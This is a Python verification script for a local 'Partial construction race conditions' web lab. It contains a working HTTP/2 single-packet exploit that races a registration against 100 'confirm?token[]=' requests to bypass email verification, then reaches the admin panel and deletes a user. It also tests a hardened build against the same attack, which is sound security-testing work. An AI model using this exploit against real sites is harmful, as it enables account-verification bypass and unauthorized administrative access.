#!/usr/bin/env python3
"""End-to-end verification for the 'Partial construction race conditions' lab.

Uses real TLS + HTTP/2 (ALPN h2) and HTTP/1.1 clients to verify:
  1. Baseline registration & confirmation flow via /resources/static/users.js
     and the local /email client (external domains only; no admin access).
  2. Parameter probing on POST /confirm (?token[]= returns "Incorrect token: Array").
  3. Sequential control: POST /register followed by POST /confirm?token[]=
     always returns 400 and leaves the account unconfirmed.
  4. Concurrent HTTP/2 single-packet batch (1 POST /register + 100 POST /confirm?token[]=)
     confirms the @ginandjuice.shop account, logs in, accesses /admin, and
     deletes user carlos -> LAB Solved.
  5. Hardened build (:6931) rejects token[]= with 400 and resists the same
     concurrent batch while preserving normal registration.
"""

import os
import re
import socket
import ssl
import sys
import time
import urllib.parse

import h2.config
import h2.connection
import h2.events

VULN_PORT = int(os.environ.get("LAB_PORT", "6930"))
SECURE_PORT = int(os.environ.get("SECURE_PORT", "6931"))
HOST = os.environ.get("LAB_HOST", "127.0.0.1")

PASS = 0
FAIL = 0
TRANSCRIPT = []


def ok(label, extra=""):
    global PASS
    PASS += 1
    print(f"[OK]   {label}" + (f" -- {extra}" if extra else ""))


def bad(label, extra=""):
    global FAIL
    FAIL += 1
    print(f"[FAIL] {label}" + (f" -- {extra}" if extra else ""))


def record(line):
    TRANSCRIPT.append(line)


class H2TlsClient:
    """Real TLS + HTTP/2 client capable of single-packet multiplexed batches."""

    def __init__(self, host: str, port: int):
        self.host = host
        self.port = port
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        ctx.set_alpn_protocols(["h2"])

        raw = socket.create_connection((host, port), timeout=10)
        self.sock = ctx.wrap_socket(raw, server_hostname="localhost")
        assert self.sock.selected_alpn_protocol() == "h2", (
            f"Expected ALPN h2, got {self.sock.selected_alpn_protocol()!r}"
        )
        self.sock.settimeout(0.25)

        cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
        self.conn = h2.connection.H2Connection(config=cfg)
        self.conn.initiate_connection()
        self.sock.sendall(self.conn.data_to_send())

        self.statuses = {}
        self.headers = {}
        self.bodies = {}
        self.ended = set()
        self._pump(0.15)

    def _pump(self, secs: float, target_sids=None):
        deadline = time.time() + secs
        while time.time() < deadline:
            if target_sids is not None and target_sids <= self.ended:
                break
            try:
                data = self.sock.recv(65535)
            except (socket.timeout, ssl.SSLWantReadError):
                break
            if not data:
                break
            for ev in self.conn.receive_data(data):
                if isinstance(ev, h2.events.ResponseReceived):
                    hdr_list = []
                    for k, v in ev.headers:
                        if k == ":status":
                            self.statuses[ev.stream_id] = int(v)
                        else:
                            hdr_list.append((k, v))
                    self.headers[ev.stream_id] = hdr_list
                elif isinstance(ev, h2.events.DataReceived):
                    self.conn.acknowledge_received_data(
                        ev.flow_controlled_length, ev.stream_id
                    )
                    self.bodies.setdefault(ev.stream_id, bytearray()).extend(ev.data)
                elif isinstance(ev, h2.events.StreamEnded):
                    self.ended.add(ev.stream_id)
            out = self.conn.data_to_send()
            if out:
                self.sock.sendall(out)
            if target_sids is not None and target_sids <= self.ended:
                break

    def queue_request(self, method: str, path: str, headers=None, body: bytes = b"") -> int:
        sid = self.conn.get_next_available_stream_id()
        h2_hdrs = [
            (":method", method),
            (":path", path),
            (":scheme", "https"),
            (":authority", f"{self.host}:{self.port}"),
        ]
        for k, v in (headers or []):
            h2_hdrs.append((k.lower(), v))
        self.conn.send_headers(sid, h2_hdrs, end_stream=(len(body) == 0))
        if body:
            self.conn.send_data(sid, body, end_stream=True)
        return sid

    def flush_and_wait(self, sids, timeout: float = 10.0):
        """Send all queued streams together in a single write and collect responses."""
        out = self.conn.data_to_send()
        if out:
            self.sock.sendall(out)
        deadline = time.time() + timeout
        target_sids = set(sids)
        while not (target_sids <= self.ended) and time.time() < deadline:
            self._pump(0.25, target_sids=target_sids)
        results = {}
        for sid in sids:
            results[sid] = (
                self.statuses.get(sid),
                self.headers.get(sid, []),
                bytes(self.bodies.get(sid, b"")).decode("utf-8", "replace"),
            )
        return results

    def request(self, method: str, path: str, headers=None, body: bytes = b"", log_label: str = ""):
        sid = self.queue_request(method, path, headers=headers, body=body)
        res = self.flush_and_wait([sid])[sid]
        status, resp_hdrs, resp_body = res
        tag = f" ({log_label})" if log_label else ""
        record(f">>> {method} {path} HTTP/2 [:{self.port}]{tag}")
        record(f"<<< {status}")
        for k, v in resp_hdrs:
            record(f"{k}: {v}")
        record("")
        if resp_body:
            record(resp_body[:500])
            record("")
        return status, resp_hdrs, resp_body

    def close(self):
        try:
            self.conn.close_connection()
            out = self.conn.data_to_send()
            if out:
                self.sock.sendall(out)
        except OSError:
            pass
        self.sock.close()


def extract_cookie(headers, name="phpsessionid"):
    for k, v in headers:
        if k.lower() == "set-cookie":
            m = re.search(rf"{re.escape(name)}=([^;]+)", v)
            if m:
                return m.group(1)
    return ""


def get_register_csrf(client: H2TlsClient):
    st, hdrs, body = client.request("GET", "/register", log_label="fetch csrf")
    sid = extract_cookie(hdrs)
    m = re.search(r'data-csrf="([0-9a-f]+)"', body)
    return sid, (m.group(1) if m else "")


def post_register(client: H2TlsClient, sid: str, csrf: str, username: str, email: str, password: str = "123"):
    form = urllib.parse.urlencode(
        {"csrf": csrf, "username": username, "email": email, "password": password}
    ).encode()
    return client.request(
        "POST",
        "/register",
        headers=[
            ("cookie", f"phpsessionid={sid}"),
            ("content-type", "application/x-www-form-urlencoded"),
        ],
        body=form,
        log_label=f"register {username}",
    )


def post_login(client: H2TlsClient, username: str, password: str = "123"):
    _, hdrs, body = client.request("GET", "/login")
    sid = extract_cookie(hdrs)
    m = re.search(r'name="csrf" value="([0-9a-f]+)"', body)
    csrf = m.group(1) if m else ""
    form = urllib.parse.urlencode(
        {"csrf": csrf, "username": username, "password": password}
    ).encode()
    st, hdrs, resp_body = client.request(
        "POST",
        "/login",
        headers=[
            ("cookie", f"phpsessionid={sid}"),
            ("content-type", "application/x-www-form-urlencoded"),
        ],
        body=form,
        log_label=f"login {username}",
    )
    new_sid = extract_cookie(hdrs) or sid
    return st, hdrs, resp_body, new_sid


def test_1_baseline():
    print("\n-- 1. Baseline: JS discovery, normal email confirmation, and access control --")
    c = H2TlsClient(HOST, VULN_PORT)
    c.request("POST", "/reset", log_label="reset vuln")

    st, _, js = c.request("GET", "/resources/static/users.js", log_label="inspect users.js")
    if st == 200 and "confirmEmail" in js and "/confirm?" in js:
        ok("users.js exposes confirmEmail and /confirm? endpoint")
    else:
        bad("users.js exposes confirmEmail and /confirm? endpoint", f"status={st}")

    sid, csrf = get_register_csrf(c)
    if sid and csrf:
        ok("GET /register issues phpsessionid cookie and CSRF token")
    else:
        bad("GET /register issues phpsessionid cookie and CSRF token")
        c.close()
        return

    st, _, _ = post_register(c, sid, csrf, "alice", "alice@example.org", "pass123")
    if st == 200:
        ok("external-domain registration returns 200")
    else:
        bad("external-domain registration returns 200", f"status={st}")

    _, _, mail_html = c.request("GET", "/email", log_label="read local email client")
    m = re.search(r"/confirm\?token=([0-9a-f]+)", mail_html)
    if m:
        ok("external-domain confirmation link appears in /email", m.group(0))
    else:
        bad("external-domain confirmation link appears in /email")
        c.close()
        return

    st, _, confirm_body = c.request("POST", m.group(0), log_label="confirm alice")
    if st == 200 and "Account registration for user alice is successful!" in confirm_body:
        ok("valid token confirms normal user account")
    else:
        bad("valid token confirms normal user account", f"status={st}")

    st, hdrs, _, alice_sid = post_login(c, "alice", "pass123")
    if st == 302 and dict(hdrs).get("location") == "/my-account":
        ok("confirmed normal user logs in")
    else:
        bad("confirmed normal user logs in", f"status={st}")

    st, _, _ = c.request(
        "GET", "/admin", headers=[("cookie", f"phpsessionid={alice_sid}")]
    )
    if st == 403:
        ok("normal user cannot access /admin (403)")
    else:
        bad("normal user cannot access /admin (403)", f"status={st}")
    c.close()


def test_2_probe_confirm():
    print("\n-- 2. Parameter probing on POST /confirm --")
    c = H2TlsClient(HOST, VULN_PORT)

    st, _, b1 = c.request("POST", "/confirm", log_label="missing token")
    if st == 400 and "Missing parameter: token" in b1:
        ok("missing token returns 400 Missing parameter: token")
    else:
        bad("missing token returns 400 Missing parameter: token", f"{st} {b1}")

    st, _, b2 = c.request("POST", "/confirm?token=", log_label="empty token")
    if st == 400 and "Missing parameter: token" in b2:
        ok("empty token= returns 400 Missing parameter: token")
    else:
        bad("empty token= returns 400 Missing parameter: token", f"{st} {b2}")

    st, _, b3 = c.request("POST", "/confirm?token[]=", log_label="array token probe")
    if st == 400 and "Incorrect token: Array" in b3:
        ok("token[]= returns 400 Incorrect token: Array (PHP array parsing confirmed)")
    else:
        bad("token[]= returns 400 Incorrect token: Array", f"{st} {b3}")
    c.close()


def test_3_sequential_control():
    print("\n-- 3. Sequential control: register then confirm?token[]= must fail --")
    c = H2TlsClient(HOST, VULN_PORT)
    sid, csrf = get_register_csrf(c)

    st, _, _ = post_register(c, sid, csrf, "seq_user", "seq_user@ginandjuice.shop", "123")
    if st == 200:
        ok("sequential registration for @ginandjuice.shop returns 200")
    else:
        bad("sequential registration for @ginandjuice.shop returns 200", f"status={st}")

    _, _, mail_html = c.request("GET", "/email")
    if "seq_user" not in mail_html:
        ok("@ginandjuice.shop mail is not exposed in external /email client")
    else:
        bad("@ginandjuice.shop mail is not exposed in external /email client")

    st, _, body = c.request("POST", "/confirm?token[]=", log_label="sequential confirm")
    if st == 400 and "Incorrect token: Array" in body:
        ok("sequential POST /confirm?token[]= after register fails with 400")
    else:
        bad("sequential POST /confirm?token[]= after register fails with 400", f"{st} {body}")

    st, _, login_body, _ = post_login(c, "seq_user", "123")
    if st == 401 and "not been confirmed" in login_body:
        ok("sequentially registered @ginandjuice.shop user remains unconfirmed")
    else:
        bad("sequentially registered @ginandjuice.shop user remains unconfirmed", f"status={st}")
    c.close()


def run_single_packet_batch(port: int, prefix: str, rounds: int = 8, confirms_per_round: int = 100):
    """Mirror Turbo Intruder's Engine.BURP2 single-packet gate loop."""
    c = H2TlsClient(HOST, port)
    sid, csrf = get_register_csrf(c)
    won_user = None
    reg_statuses = []
    confirm_200_count = 0
    confirm_400_count = 0

    for i in range(rounds):
        uname = f"{prefix}_{i}"
        form = urllib.parse.urlencode(
            {
                "csrf": csrf,
                "username": uname,
                "email": f"{uname}@ginandjuice.shop",
                "password": "123",
            }
        ).encode()
        reg_sid = c.queue_request(
            "POST",
            "/register",
            headers=[
                ("cookie", f"phpsessionid={sid}"),
                ("content-type", "application/x-www-form-urlencoded"),
            ],
            body=form,
        )
        confirm_sids = []
        for _ in range(confirms_per_round):
            csid = c.queue_request(
                "POST",
                "/confirm?token[]=",
                headers=[
                    ("cookie", f"phpsessionid={sid}"),
                    ("content-type", "application/x-www-form-urlencoded"),
                ],
                body=b"",
            )
            confirm_sids.append(csid)

        results = c.flush_and_wait([reg_sid] + confirm_sids, timeout=10.0)
        reg_statuses.append(results[reg_sid][0])
        for csid in confirm_sids:
            st, _, body = results[csid]
            if st == 200 and f"Account registration for user {uname} is successful!" in body:
                confirm_200_count += 1
                if won_user is None:
                    won_user = uname
                    record(f"!!! RACE HIT on round {i} (stream {csid}):")
                    record(f"POST /confirm?token[]= HTTP/2 -> 200 OK")
                    record(body[:320])
                    record("")
            elif st == 400:
                confirm_400_count += 1

        if won_user is not None:
            break

    c.close()
    return won_user, reg_statuses, confirm_200_count, confirm_400_count


def test_4_single_packet_race():
    print("\n-- 4. HTTP/2 single-packet batch confirms @ginandjuice.shop account and solves lab --")
    won_user, reg_statuses, c200, c400 = run_single_packet_batch(
        VULN_PORT, "thuan1", rounds=10, confirms_per_round=100
    )
    if won_user and c200 >= 1:
        ok(
            "single-packet HTTP/2 batch bypassed email verification",
            f"user={won_user}, confirm_200={c200}, confirm_400={c400}, reg_statuses={reg_statuses}",
        )
    else:
        bad(
            "single-packet HTTP/2 batch bypassed email verification",
            f"c200={c200}, c400={c400}, reg_statuses={reg_statuses}",
        )
        return

    c = H2TlsClient(HOST, VULN_PORT)
    st, hdrs, _, admin_sid = post_login(c, won_user, "123")
    if st == 302 and dict(hdrs).get("location") == "/my-account":
        ok("confirmed @ginandjuice.shop user logs in", won_user)
    else:
        bad("confirmed @ginandjuice.shop user logs in", f"status={st}")
        c.close()
        return

    st, _, admin_html = c.request(
        "GET",
        "/admin",
        headers=[("cookie", f"phpsessionid={admin_sid}")],
        log_label="open admin panel",
    )
    if st == 200 and "carlos" in admin_html:
        ok("/admin panel accessible and lists carlos")
    else:
        bad("/admin panel accessible and lists carlos", f"status={st}")

    st, hdrs, _ = c.request(
        "GET",
        "/admin/delete?username=carlos",
        headers=[("cookie", f"phpsessionid={admin_sid}")],
        log_label="delete carlos",
    )
    if st == 302:
        ok("DELETE carlos redirects back to /admin")
    else:
        bad("DELETE carlos redirects back to /admin", f"status={st}")

    loc = dict(hdrs).get("location", "/admin?msg=deleted")
    st, _, solved_html = c.request(
        "GET",
        loc,
        headers=[("cookie", f"phpsessionid={admin_sid}")],
        log_label="verify solved state",
    )
    if (
        st == 200
        and "User deleted successfully!" in solved_html
        and "Congratulations, you solved the lab!" in solved_html
        and "carlos - " not in solved_html
    ):
        ok("lab solved banner shown and carlos removed from users")
    else:
        bad("lab solved banner shown and carlos removed from users", f"status={st}")
    c.close()


def test_5_secure_build():
    print("\n-- 5. Hardened build (:6931) resists token[]= and concurrent batch --")
    c = H2TlsClient(HOST, SECURE_PORT)
    c.request("POST", "/reset", log_label="reset secure")

    st, _, body = c.request("POST", "/confirm?token[]=", log_label="secure array probe")
    if st == 400 and "Invalid token" in body and "Array" not in body:
        ok("hardened build rejects token[]= without type juggling")
    else:
        bad("hardened build rejects token[]= without type juggling", f"{st} {body}")

    # Verify legitimate registration still works on hardened build
    sid, csrf = get_register_csrf(c)
    st, _, _ = post_register(c, sid, csrf, "bob", "bob@example.org", "pass123")
    _, _, mail_html = c.request("GET", "/email")
    m = re.search(r"/confirm\?token=([0-9a-f]+)", mail_html)
    if st == 200 and m:
        st2, _, b2 = c.request("POST", m.group(0), log_label="secure legit confirm")
        if st2 == 200 and "Account registration for user bob is successful!" in b2:
            ok("hardened build still allows legitimate confirmation")
        else:
            bad("hardened build still allows legitimate confirmation", f"status={st2}")
    else:
        bad("hardened build sends legitimate mail")
    c.close()

    won_user, reg_statuses, c200, c400 = run_single_packet_batch(
        SECURE_PORT, "sec_race", rounds=5, confirms_per_round=100
    )
    if won_user is None and c200 == 0 and all(s == 200 for s in reg_statuses):
        ok(
            "hardened build blocks single-packet race across 500 concurrent confirms",
            f"confirm_200={c200}, confirm_400={c400}",
        )
    else:
        bad(
            "hardened build blocks single-packet race",
            f"won_user={won_user}, c200={c200}, reg_statuses={reg_statuses}",
        )


def main():
    print(f"Target: vulnerable https://{HOST}:{VULN_PORT}   secure https://{HOST}:{SECURE_PORT}")
    try:
        test_1_baseline()
        test_2_probe_confirm()
        test_3_sequential_control()
        test_4_single_packet_race()
        test_5_secure_build()
    except Exception as exc:  # noqa: BLE001
        import traceback
        traceback.print_exc()
        bad("verification run completed without exception", repr(exc))

    print(f"\n{PASS} passed, {FAIL} failed")
    print("RESULT: SOLVED" if FAIL == 0 else "RESULT: FAILED")

    out = os.path.join(
        os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
        "evidence",
        "raw-verify-transcript.txt",
    )
    os.makedirs(os.path.dirname(out), exist_ok=True)
    with open(out, "w", encoding="utf-8") as fh:
        fh.write("Partial construction race conditions -- raw HTTP/2 transcript\n")
        fh.write(f"vulnerable https://{HOST}:{VULN_PORT}   secure https://{HOST}:{SECURE_PORT}\n\n")
        fh.write("\n".join(TRANSCRIPT))
    print(f"transcript: {out}")
    return 0 if FAIL == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
